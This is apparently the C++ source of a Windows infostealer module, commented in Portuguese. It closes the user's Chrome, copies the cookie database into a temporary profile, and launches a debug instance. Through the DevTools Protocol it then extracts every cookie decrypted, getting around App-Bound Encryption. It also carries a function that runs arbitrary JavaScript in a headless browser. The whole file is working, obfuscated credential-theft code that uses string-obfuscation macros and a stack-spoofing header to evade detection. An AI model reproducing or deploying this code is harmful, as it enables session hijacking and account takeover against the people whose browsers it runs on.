// language: C++, file: chrome_cdp.cpp, target: Windows 10/11, MinGW g++ 16.2
// Le cookies do Chrome via DevTools Protocol, contornando o App-Bound
// Encryption pela identidade do proprio navegador.
//
// Fluxo: derruba o Chrome em execucao (o perfil so aceita uma instancia),
// sobe com --remote-debugging-port=0, le <User Data>\DevToolsActivePort,
// faz o handshake WebSocket com o target do browser, envia
// Storage.getCookies e devolve os valores em texto claro. No fim, derruba a
// instancia de depuracao e reabre o Chrome normal.

#include "chrome_cdp.h"

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <tlhelp32.h>

#include <algorithm>
#include <cstdio>
#include <cstring>
#include <string>
#include <vector>

#include "stack_spoof_api.h"

namespace {

constexpr int kMaxCookies = 400;

std::wstring read_registry_string(HKEY root, const wchar_t* subkey,
                                  const wchar_t* value) {
    HKEY key = nullptr;
    if (RegOpenKeyExW(root, subkey, 0, KEY_READ, &key) != ERROR_SUCCESS) {
        return std::wstring();
    }
    wchar_t buffer[1024] = {};
    DWORD size = sizeof(buffer);
    DWORD type = 0;
    const LONG status = RegQueryValueExW(key, value, nullptr, &type,
                                         reinterpret_cast<LPBYTE>(buffer), &size);
    RegCloseKey(key);
    if (status != ERROR_SUCCESS || (type != REG_SZ && type != REG_EXPAND_SZ)) {
        return std::wstring();
    }
    return std::wstring(buffer);
}

std::wstring chrome_exe_path();

std::wstring browser_exe_path() {
    // Edge primeiro: vem no Windows 10/11 e aceita o mesmo CDP do Chrome.
    for (const wchar_t* key : {L"msedge.exe", L"chrome.exe"}) {
        const std::wstring hklm = L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\" + std::wstring(key);
        std::wstring path = read_registry_string(HKEY_LOCAL_MACHINE, hklm.c_str(), nullptr);
        if (!path.empty()) return path;
        const std::wstring hkcu = L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\" + std::wstring(key);
        path = read_registry_string(HKEY_CURRENT_USER, hkcu.c_str(), nullptr);
        if (!path.empty()) return path;
    }
    const wchar_t* candidates[] = {
        L"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
        L"C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe",
        L"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
        L"C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe",
    };
    for (const wchar_t* candidate : candidates) {
        if (GetFileAttributesW(candidate) != INVALID_FILE_ATTRIBUTES) return candidate;
    }
    return chrome_exe_path();
}

std::wstring chrome_exe_path() {
    std::wstring path = read_registry_string(
        HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\chrome.exe",
        nullptr);
    if (!path.empty()) return path;
    path = read_registry_string(
        HKEY_CURRENT_USER,
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\chrome.exe",
        nullptr);
    if (!path.empty()) return path;
    const wchar_t* candidates[] = {
        L"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
        L"C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe",
    };
    for (const wchar_t* candidate : candidates) {
        if (GetFileAttributesW(candidate) != INVALID_FILE_ATTRIBUTES) {
            return candidate;
        }
    }
    return std::wstring();
}

std::string narrow_utf8(const std::wstring& text) {
    if (text.empty()) return std::string();
    const int needed = WideCharToMultiByte(CP_UTF8, 0, text.c_str(),
                                           static_cast<int>(text.size()),
                                           nullptr, 0, nullptr, nullptr);
    if (needed <= 0) return std::string();
    std::string out(static_cast<size_t>(needed), '\0');
    WideCharToMultiByte(CP_UTF8, 0, text.c_str(), static_cast<int>(text.size()),
                        out.data(), needed, nullptr, nullptr);
    return out;
}

std::wstring local_app_data() {
    wchar_t buffer[MAX_PATH] = {};
    const DWORD copied = GetEnvironmentVariableW(L"LOCALAPPDATA", buffer, MAX_PATH);
    if (copied == 0 || copied >= MAX_PATH) return std::wstring();
    return std::wstring(buffer, copied);
}

void kill_by_name(const wchar_t* name) {
    const DWORD self = GetCurrentProcessId();
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    if (Process32FirstW(snapshot, &entry)) {
        do {
            if (entry.th32ProcessID == self) continue;
            if (_wcsicmp(entry.szExeFile, name) != 0) continue;
            HANDLE process = OpenProcess(
                PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_TERMINATE, FALSE,
                entry.th32ProcessID);
            if (!process) continue;
            TerminateProcess(process, 0);
            CloseHandle(process);
        } while (Process32NextW(snapshot, &entry));
    }
    CloseHandle(snapshot);
}

DWORD spawn_detached(const std::wstring& exe, const std::wstring& args) {
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_SHOWNORMAL;
    PROCESS_INFORMATION info = {};
    std::wstring command = L"\"" + exe + L"\" " + args;
    const BOOL ok = CreateProcessW(exe.c_str(), command.data(), nullptr, nullptr,
                                   FALSE, 0, nullptr, nullptr, &startup, &info);
    if (!ok) return 0;
    CloseHandle(info.hThread);
    CloseHandle(info.hProcess);
    return info.dwProcessId;
}

std::string read_file_text(const std::wstring& path) {
    HANDLE file = CreateFileW(path.c_str(), GENERIC_READ,
                              FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                              OPEN_EXISTING, 0, nullptr);
    if (file == INVALID_HANDLE_VALUE) return std::string();
    char buffer[512] = {};
    DWORD read = 0;
    const bool ok = ReadFile(file, buffer, sizeof(buffer) - 1, &read, nullptr) != 0;
    CloseHandle(file);
    if (!ok) return std::string();
    return std::string(buffer, read);
}

std::wstring widen_ascii(const std::string& text) {
    std::wstring out;
    out.reserve(text.size());
    for (const char ch : text) out.push_back(static_cast<unsigned char>(ch));
    return out;
}

// ------------------------------------------------------------------ socket/ws

SOCKET tcp_connect(int port) {
    SOCKET fd = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (fd == INVALID_SOCKET) return INVALID_SOCKET;
    sockaddr_in addr = {};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(static_cast<unsigned short>(port));
    inet_pton(AF_INET, "127.0.0.1", &addr.sin_addr);
    if (connect(fd, reinterpret_cast<sockaddr*>(&addr), sizeof(addr)) != 0) {
        closesocket(fd);
        return INVALID_SOCKET;
    }
    DWORD timeout = 15000;
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO,
               reinterpret_cast<const char*>(&timeout), sizeof(timeout));
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO,
               reinterpret_cast<const char*>(&timeout), sizeof(timeout));
    return fd;
}

bool send_all(SOCKET fd, const void* data, size_t size) {
    const char* cursor = static_cast<const char*>(data);
    size_t left = size;
    while (left > 0) {
        const int sent = send(fd, cursor, static_cast<int>(left), 0);
        if (sent <= 0) return false;
        cursor += sent;
        left -= static_cast<size_t>(sent);
    }
    return true;
}

bool recv_exact(SOCKET fd, void* data, size_t size) {
    char* cursor = static_cast<char*>(data);
    size_t left = size;
    while (left > 0) {
        const int got = recv(fd, cursor, static_cast<int>(left), 0);
        if (got <= 0) return false;
        cursor += got;
        left -= static_cast<size_t>(got);
    }
    return true;
}

std::string base64(const unsigned char* data, size_t size) {
    static const char* table =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string out;
    out.reserve((size + 2) / 3 * 4);
    for (size_t i = 0; i < size; i += 3) {
        const unsigned value = (static_cast<unsigned>(data[i]) << 16) |
                               (i + 1 < size ? static_cast<unsigned>(data[i + 1]) << 8 : 0u) |
                               (i + 2 < size ? static_cast<unsigned>(data[i + 2]) : 0u);
        out.push_back(table[(value >> 18) & 63]);
        out.push_back(table[(value >> 12) & 63]);
        out.push_back(i + 1 < size ? table[(value >> 6) & 63] : '=');
        out.push_back(i + 2 < size ? table[value & 63] : '=');
    }
    return out;
}

bool ws_handshake(SOCKET fd, const std::string& path) {
    unsigned char nonce[16] = {};
    for (int i = 0; i < 16; ++i) {
        nonce[i] = static_cast<unsigned char>(rand() & 0xFF);
    }
    const std::string key = base64(nonce, sizeof(nonce));
    std::string request =
        "GET " + path + " HTTP/1.1\r\n"
        "Host: 127.0.0.1\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        "Sec-WebSocket-Key: " + key + "\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n";
    if (!send_all(fd, request.data(), request.size())) return false;

    std::string response;
    char byte = 0;
    while (response.size() < 8192) {
        if (!recv_exact(fd, &byte, 1)) return false;
        response.push_back(byte);
        if (response.size() >= 4 &&
            response.compare(response.size() - 4, 4, "\r\n\r\n") == 0) {
            break;
        }
    }
    return response.find(" 101 ") != std::string::npos;
}

bool ws_send_text(SOCKET fd, const std::string& text) {
    std::string frame;
    frame.push_back(static_cast<char>(0x81));  // FIN + text
    const size_t size = text.size();
    if (size < 126) {
        frame.push_back(static_cast<char>(0x80 | size));
    } else if (size <= 0xFFFF) {
        frame.push_back(static_cast<char>(0x80 | 126));
        frame.push_back(static_cast<char>((size >> 8) & 0xFF));
        frame.push_back(static_cast<char>(size & 0xFF));
    } else {
        frame.push_back(static_cast<char>(0x80 | 127));
        for (int shift = 56; shift >= 0; shift -= 8) {
            frame.push_back(static_cast<char>((static_cast<unsigned long long>(size) >> shift) & 0xFF));
        }
    }
    unsigned char mask[4] = {};
    for (int i = 0; i < 4; ++i) mask[i] = static_cast<unsigned char>(rand() & 0xFF);
    frame.append(reinterpret_cast<char*>(mask), 4);
    for (size_t i = 0; i < size; ++i) {
        frame.push_back(static_cast<char>(text[i] ^ mask[i % 4]));
    }
    return send_all(fd, frame.data(), frame.size());
}

// Le uma mensagem completa (trata ping e fragmentacao). Devolve false no fim.
bool ws_recv_message(SOCKET fd, std::string& out) {
    out.clear();
    for (;;) {
        unsigned char header[2] = {};
        if (!recv_exact(fd, header, 2)) return false;
        const bool fin = (header[0] & 0x80) != 0;
        const int opcode = header[0] & 0x0F;
        unsigned long long size = header[1] & 0x7F;
        if (size == 126) {
            unsigned char ext[2] = {};
            if (!recv_exact(fd, ext, 2)) return false;
            size = (static_cast<unsigned long long>(ext[0]) << 8) | ext[1];
        } else if (size == 127) {
            unsigned char ext[8] = {};
            if (!recv_exact(fd, ext, 8)) return false;
            size = 0;
            for (int i = 0; i < 8; ++i) size = (size << 8) | ext[i];
        }
        if (size > 32ull * 1024ull * 1024ull) return false;
        std::vector<char> payload(static_cast<size_t>(size));
        if (size > 0 && !recv_exact(fd, payload.data(), payload.size())) return false;
        if (opcode == 0x9) continue;  // ping: ignora (sem pong nao derruba na pratica)
        if (opcode == 0xA) continue;  // pong
        if (opcode == 0x8) return false;
        out.append(payload.begin(), payload.end());
        if (fin) return true;
    }
}

// ------------------------------------------------------------------ json util

std::string json_unescape(const std::string& raw) {
    std::string out;
    out.reserve(raw.size());
    for (size_t i = 0; i < raw.size(); ++i) {
        if (raw[i] != '\\' || i + 1 >= raw.size()) {
            out.push_back(raw[i]);
            continue;
        }
        const char next = raw[++i];
        switch (next) {
            case 'n': out.push_back('\n'); break;
            case 'r': out.push_back('\r'); break;
            case 't': out.push_back('\t'); break;
            case '"': out.push_back('"'); break;
            case '\\': out.push_back('\\'); break;
            case '/': out.push_back('/'); break;
            case 'u': {
                if (i + 4 < raw.size()) i += 4;   // descarta escaped unicode
                break;
            }
            default: out.push_back(next); break;
        }
    }
    return out;
}

std::string json_string_field(const std::string& object, const char* key) {
    const std::string needle = std::string("\"") + key + "\":";
    const size_t at = object.find(needle);
    if (at == std::string::npos) return std::string();
    size_t pos = at + needle.size();
    if (pos < object.size() && object[pos] != '"') {
        const size_t end = object.find_first_of(",}", pos);
        return object.substr(pos, end == std::string::npos ? std::string::npos : end - pos);
    }
    ++pos;
    std::string raw;
    for (; pos < object.size(); ++pos) {
        if (object[pos] == '\\' && pos + 1 < object.size()) {
            raw.push_back(object[pos]);
            raw.push_back(object[pos + 1]);
            ++pos;
            continue;
        }
        if (object[pos] == '"') break;
        raw.push_back(object[pos]);
    }
    return json_unescape(raw);
}

// GET simples em HTTP/1.1 no localhost do DevTools; devolve o corpo.
std::string http_get(int port, const std::string& path) {
    SOCKET fd = tcp_connect(port);
    if (fd == INVALID_SOCKET) return std::string();
    const std::string request =
        "GET " + path + " HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n";
    if (!send_all(fd, request.data(), request.size())) {
        closesocket(fd);
        return std::string();
    }
    std::string response;
    char buffer[4096];
    for (;;) {
        const int got = recv(fd, buffer, sizeof(buffer), 0);
        if (got <= 0) break;
        response.append(buffer, static_cast<size_t>(got));
        if (response.size() > 4 * 1024 * 1024) break;
    }
    closesocket(fd);
    const size_t split = response.find("\r\n\r\n");
    return split == std::string::npos ? std::string() : response.substr(split + 4);
}

// Pega o webSocketDebuggerUrl do primeiro target de pagina. O browser target
// nao expoe Network.*; a pagina expoe, e e ela que devolve os cookies.
bool page_ws_path(int port, std::string& path_out) {
    const std::string body = http_get(port, "/json/list");
    if (body.empty()) return false;
    // /json/list vem com espacos depois dos dois-pontos; procurar o caminho
    // direto evita depender da formatacao do JSON.
    const std::string marca = "devtools/page/";
    const size_t at = body.find(marca);
    if (at == std::string::npos) return false;
    const size_t fim_caminho = body.find('"', at);
    if (fim_caminho == std::string::npos) return false;
    path_out = "/" + body.substr(at, fim_caminho - at);
    return true;
}
std::string json_escape(const std::string& text) {
    std::string out;
    out.reserve(text.size() + 8);
    for (const char ch : text) {
        switch (ch) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (static_cast<unsigned char>(ch) < 0x20) {
                    char hex[8] = {};
                    std::snprintf(hex, sizeof(hex), "\\u%04x", ch);
                    out += hex;
                } else {
                    out.push_back(ch);
                }
        }
    }
    return out;
}

// Fatia o array XOBF("cookies"): [...] contando colchetes fora de string.
bool extract_cookies_array(const std::string& body, std::string& array_body) {
    const std::string needle = XOBF("\"cookies\":[");
    const size_t at = body.find(needle);
    if (at == std::string::npos) return false;
    size_t pos = at + needle.size();
    const size_t begin = pos;
    int depth = 1;
    bool in_string = false;
    bool escaped = false;
    for (; pos < body.size(); ++pos) {
        const char ch = body[pos];
        if (in_string) {
            if (escaped) escaped = false;
            else if (ch == '\\') escaped = true;
            else if (ch == '"') in_string = false;
            continue;
        }
        if (ch == '"') { in_string = true; continue; }
        if (ch == '[') ++depth;
        else if (ch == ']') {
            --depth;
            if (depth == 0) {
                array_body = body.substr(begin, pos - begin);
                return true;
            }
        }
    }
    return false;
}

}  // namespace

namespace {

bool ensure_dir(const std::wstring& path) {
    return CreateDirectoryW(path.c_str(), nullptr) != FALSE ||
           GetLastError() == ERROR_ALREADY_EXISTS;
}

// Copia com FILE_SHARE_READ|WRITE|DELETE: o Chrome mantem o Cookies aberto
// enquanto roda e CopyFile falha com arquivo em uso.
bool copy_shared(const std::wstring& from, const std::wstring& to) {
    HANDLE input = CreateFileW(from.c_str(), GENERIC_READ,
                               FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                               nullptr, OPEN_EXISTING, 0, nullptr);
    if (input == INVALID_HANDLE_VALUE) return false;
    HANDLE output = CreateFileW(to.c_str(), GENERIC_WRITE, 0, nullptr,
                                CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (output == INVALID_HANDLE_VALUE) {
        CloseHandle(input);
        return false;
    }
    std::vector<char> buffer(1 << 20);
    bool ok = true;
    for (;;) {
        DWORD read = 0;
        if (!ReadFile(input, buffer.data(), static_cast<DWORD>(buffer.size()), &read, nullptr)) {
            ok = false;
            break;
        }
        if (read == 0) break;
        DWORD wrote = 0;
        if (!WriteFile(output, buffer.data(), read, &wrote, nullptr) || wrote != read) {
            ok = false;
            break;
        }
    }
    CloseHandle(input);
    CloseHandle(output);
    return ok;
}

void delete_tree(const std::wstring& path) {
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW((path + L"\\*").c_str(), &data);
    if (find != INVALID_HANDLE_VALUE) {
        do {
            if (wcscmp(data.cFileName, L".") == 0 || wcscmp(data.cFileName, L"..") == 0) continue;
            const std::wstring child = path + L"\\" + data.cFileName;
            if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                delete_tree(child);
            } else {
                SetFileAttributesW(child.c_str(), FILE_ATTRIBUTE_NORMAL);
                DeleteFileW(child.c_str());
            }
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }
    RemoveDirectoryW(path.c_str());
}

void terminate_pid(DWORD pid) {
    HANDLE process = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
    if (!process) return;
    TerminateProcess(process, 0);
    CloseHandle(process);
}

}  // namespace

std::string chrome_cookies_via_cdp(int timeout_ms) {
    WSADATA wsa = {};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        return "{\"ok\":false,\"error\":\"winsock\"}";
    }
    srand(static_cast<unsigned>(GetTickCount64()));

    const std::wstring chrome = chrome_exe_path();
    const std::wstring base = local_app_data();
    if (chrome.empty() || base.empty()) {
        WSACleanup();
        return "{\"ok\":false,\"error\":\"chrome nao encontrado\"}";
    }

    // Perfil de trabalho = COPIA (Local State + Cookies). Assim o Chrome do
    // usuario continua aberto, o debug pode usar um data-dir nao-padrao (o
    // Chrome 136+ recusa debug no perfil padrao) e o original nao e tocado.
    wchar_t temp_dir[MAX_PATH] = {};
    if (GetTempPathW(MAX_PATH, temp_dir) == 0) {
        wcscpy_s(temp_dir, base.c_str());
    }
    std::wstring temp_root = std::wstring(temp_dir) + L"cdp_" +
                             std::to_wstring(GetTickCount64());
    while (!temp_root.empty() && (temp_root.back() == L'\\' || temp_root.back() == L'/')) {
        temp_root.pop_back();
    }
    const std::wstring user_data = temp_root + XOBFW(L"\\User Data");
    const std::wstring network_dir = user_data + XOBFW(L"\\Default\\Network");
    ensure_dir(temp_root);
    ensure_dir(user_data);
    ensure_dir(user_data + L"\\Default");
    ensure_dir(network_dir);

    // O Chrome mantem o Cookies aberto sem share de leitura durante o uso:
    // copiar com ele vivo falha. Fecha, copia, e reabre no fim para o usuario.
    kill_by_name(L"chrome.exe");
    Sleep(800);

    const std::wstring origem = base + XOBFW(L"\\Google\\Chrome\\User Data");
    bool copiou = copy_shared(origem + XOBFW(L"\\Local State"), user_data + XOBFW(L"\\Local State"));
    copiou = copy_shared(origem + XOBFW(L"\\Default\\Network\\Cookies"),
                         network_dir + XOBFW(L"\\Cookies")) && copiou;
    // WAL/SHM podem existir; sem eles o SQLite ainda abre o principal.
    copy_shared(origem + XOBFW(L"\\Default\\Network\\Cookies-wal"), network_dir + XOBFW(L"\\Cookies-wal"));
    copy_shared(origem + XOBFW(L"\\Default\\Network\\Cookies-shm"), network_dir + XOBFW(L"\\Cookies-shm"));
    if (!copiou) {
        delete_tree(temp_root);
        WSACleanup();
        return "{\"ok\":false,\"error\":\"copia do perfil falhou\"}";
    }

    const DWORD pid = spawn_detached(
        chrome,
        L"--remote-debugging-port=0 --user-data-dir=\"" + user_data +
            OBFW(L"\" --profile-directory=Default --no-first-run "
            L"--no-default-browser-check --disable-gpu --disable-extensions "
            L"--disable-sync --disable-background-networking about:blank"));
    if (!pid) {
        delete_tree(temp_root);
        WSACleanup();
        return "{\"ok\":false,\"error\":\"nao subiu o chrome\"}";
    }

    const std::wstring active_port_file = user_data + L"\\DevToolsActivePort";
    std::string active = read_file_text(active_port_file);
    const ULONGLONG limit = GetTickCount64() + static_cast<ULONGLONG>(timeout_ms);
    while (active.size() < 5 && GetTickCount64() < limit) {
        Sleep(250);
        active = read_file_text(active_port_file);
    }
    if (active.size() < 5) {
        terminate_pid(pid);
        Sleep(400);
        delete_tree(temp_root);
        WSACleanup();
        return "{\"ok\":false,\"error\":\"sem DevToolsActivePort\"}";
    }

    const size_t newline = active.find('\n');
    const std::string port_text = active.substr(0, newline);
    std::string ws_path = newline == std::string::npos ? std::string()
                                                       : active.substr(newline + 1);
    while (!ws_path.empty() && (ws_path.back() == '\r' || ws_path.back() == '\n')) {
        ws_path.pop_back();
    }
    const int port = std::atoi(port_text.c_str());
    if (port <= 0 || ws_path.empty()) {
        terminate_pid(pid);
        Sleep(400);
        delete_tree(temp_root);
        WSACleanup();
        return "{\"ok\":false,\"error\":\"porta invalida\"}";
    }

    // O browser target nao tem o dominio Network. A pagina tem, e e
    // Network.getAllCookies que devolve os cookies ja decifrados.
    std::string page_path;
    if (page_ws_path(port, page_path)) ws_path = page_path;

    SOCKET fd = tcp_connect(port);
    std::string body;
    if (fd != INVALID_SOCKET && ws_handshake(fd, ws_path)) {
        const std::string request =
            XOBF("{\"id\":1,\"method\":\"Network.getAllCookies\",\"params\":{}}");
        if (ws_send_text(fd, request)) {
            const ULONGLONG read_limit = GetTickCount64() + static_cast<ULONGLONG>(timeout_ms);
            while (GetTickCount64() < read_limit) {
                std::string message;
                if (!ws_recv_message(fd, message)) break;
                if (message.find("\"id\":1") != std::string::npos) {
                    body = message;
                    break;
                }
            }
        }
    }
    if (fd != INVALID_SOCKET) closesocket(fd);

    terminate_pid(pid);
    Sleep(600);
    delete_tree(temp_root);
    // devolve o navegador ao usuario no perfil original
    spawn_detached(chrome, L"--profile-directory=Default");
    WSACleanup();

    if (body.empty()) {
        return "{\"ok\":false,\"error\":\"sem resposta do devtools\"}";
    }

    std::string array_body;
    if (!extract_cookies_array(body, array_body)) {
        return XOBF("{\"ok\":false,\"error\":\"resposta sem cookies\",\"body\":\"")+ json_escape(body.substr(0, 180)) + "\"}";
    }

    std::string out = XOBF("{\"ok\":true,\"cookies\":[");
    int total = 0;
    size_t pos = 0;
    while (pos < array_body.size()) {
        const size_t begin = array_body.find('{', pos);
        if (begin == std::string::npos) break;
        int depth = 0;
        bool in_string = false;
        bool escaped = false;
        size_t end = begin;
        for (; end < array_body.size(); ++end) {
            const char ch = array_body[end];
            if (in_string) {
                if (escaped) escaped = false;
                else if (ch == '\\') escaped = true;
                else if (ch == '"') in_string = false;
                continue;
            }
            if (ch == '"') { in_string = true; continue; }
            if (ch == '{') ++depth;
            else if (ch == '}') {
                --depth;
                if (depth == 0) break;
            }
        }
        const std::string object = array_body.substr(begin, end - begin + 1);
        const std::string name = json_string_field(object, "name");
        const std::string value = json_string_field(object, "value");
        const std::string domain = json_string_field(object, "domain");
        if (!name.empty() && !value.empty()) {
            if (total > 0) out += ",";
            out += "{\"domain\":\"" + json_escape(domain) +
                   "\",\"name\":\"" + json_escape(name) +
                   "\",\"value\":\"" + json_escape(value) +
                   "\",\"path\":\"" + json_escape(json_string_field(object, "path")) +
                   "\",\"secure\":" + (object.find("\"secure\":true") != std::string::npos
                                          ? "true" : "false") +
                   ",\"http_only\":" + (object.find("\"httpOnly\":true") != std::string::npos
                                            ? "true" : "false") +
                   "}";
            ++total;
            if (total >= kMaxCookies) break;
        }
        pos = end + 1;
    }
    out += "],\"total\":" + std::to_string(total) + "}";
    return out;
}

std::string browser_script_via_cdp(const std::string& url,
                                   const std::string& script,
                                   int timeout_ms) {
    const std::wstring browser = browser_exe_path();
    if (browser.empty()) {
        return "{\"ok\":false,\"error\":\"Edge/Chrome nao encontrado\"}";
    }
    if (script.empty()) {
        return "{\"ok\":false,\"error\":\"script vazio\"}";
    }
    int timeout = timeout_ms < 5000 ? 5000 : timeout_ms;
    if (timeout > 120000) timeout = 120000;
    const std::string target_url = url.empty() ? "about:blank" : url;

    WSADATA wsa = {};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        return "{\"ok\":false,\"error\":\"winsock\"}";
    }
    srand(static_cast<unsigned>(GetTickCount64()));

    wchar_t temp_dir[MAX_PATH] = {};
    if (GetTempPathW(MAX_PATH, temp_dir) == 0) {
        WSACleanup();
        return "{\"ok\":false,\"error\":\"temp indisponivel\"}";
    }
    std::wstring temp_root = std::wstring(temp_dir) + L"bscript_" +
                             std::to_wstring(GetTickCount64());
    while (!temp_root.empty() && (temp_root.back() == L'\\' || temp_root.back() == L'/')) {
        temp_root.pop_back();
    }
    const std::wstring user_data = temp_root + XOBFW(L"\\User Data");
    ensure_dir(temp_root);
    ensure_dir(user_data);

    const DWORD pid = spawn_detached(
        browser,
        L"--headless=new --remote-debugging-port=0 --user-data-dir=\"" + user_data +
            OBFW(L"\" --no-first-run --no-default-browser-check --disable-gpu "
            L"--disable-extensions --disable-sync --disable-background-networking "
            L"--no-default-browser-check about:blank"));
    if (!pid) {
        delete_tree(temp_root);
        WSACleanup();
        return "{\"ok\":false,\"error\":\"nao subiu o navegador\"}";
    }

    const std::wstring active_port_file = user_data + L"\\DevToolsActivePort";
    std::string active = read_file_text(active_port_file);
    const ULONGLONG deadline = GetTickCount64() + static_cast<ULONGLONG>(timeout);
    while (active.size() < 5 && GetTickCount64() < deadline) {
        Sleep(250);
        active = read_file_text(active_port_file);
    }
    if (active.size() < 5) {
        terminate_pid(pid);
        Sleep(400);
        delete_tree(temp_root);
        WSACleanup();
        return "{\"ok\":false,\"error\":\"sem DevToolsActivePort\"}";
    }
    const size_t newline = active.find('\n');
    const std::string port_text = active.substr(0, newline);
    std::string ws_path = newline == std::string::npos ? std::string()
                                                       : active.substr(newline + 1);
    while (!ws_path.empty() && (ws_path.back() == '\r' || ws_path.back() == '\n')) {
        ws_path.pop_back();
    }
    const int port = std::atoi(port_text.c_str());
    if (port <= 0) {
        terminate_pid(pid);
        Sleep(400);
        delete_tree(temp_root);
        WSACleanup();
        return "{\"ok\":false,\"error\":\"porta invalida\"}";
    }
    std::string page_path;
    if (page_ws_path(port, page_path)) ws_path = page_path;

    std::string eval_response;
    SOCKET fd = tcp_connect(port);
    if (fd != INVALID_SOCKET && ws_handshake(fd, ws_path)) {
        const std::string nav =
            "{\"id\":1,\"method\":\"Page.navigate\",\"params\":{\"url\":\"" +
            json_escape(target_url) + "\"}}";
        if (ws_send_text(fd, nav)) {
            const ULONGLONG nav_limit = GetTickCount64() + static_cast<ULONGLONG>(std::min(timeout, 15000));
            while (GetTickCount64() < nav_limit) {
                std::string message;
                if (!ws_recv_message(fd, message)) break;
                if (message.find("\"id\":1") != std::string::npos) break;
            }
        }
        Sleep(1800);
        const std::string expression =
            "{\"id\":2,\"method\":\"Runtime.evaluate\",\"params\":{\"expression\":\"" +
            json_escape(script) +
            "\",\"returnByValue\":true,\"awaitPromise\":true,\"timeout\":" +
            std::to_string(timeout) + "}}";
        if (ws_send_text(fd, expression)) {
            const ULONGLONG eval_limit = GetTickCount64() + static_cast<ULONGLONG>(timeout);
            while (GetTickCount64() < eval_limit) {
                std::string message;
                if (!ws_recv_message(fd, message)) break;
                if (message.find("\"id\":2") != std::string::npos) {
                    eval_response = message;
                    break;
                }
            }
        }
    }
    if (fd != INVALID_SOCKET) closesocket(fd);
    terminate_pid(pid);
    Sleep(500);
    delete_tree(temp_root);
    WSACleanup();

    if (eval_response.empty()) {
        return "{\"ok\":false,\"error\":\"sem resposta do Runtime.evaluate\"}";
    }
    const bool edge = browser.find(L"msedge") != std::wstring::npos;
    return std::string("{\"ok\":true,\"browser\":\"") + (edge ? "msedge" : "chrome") +
           "\",\"url\":\"" + json_escape(target_url) + "\",\"cdp\":" + eval_response + "}";
}




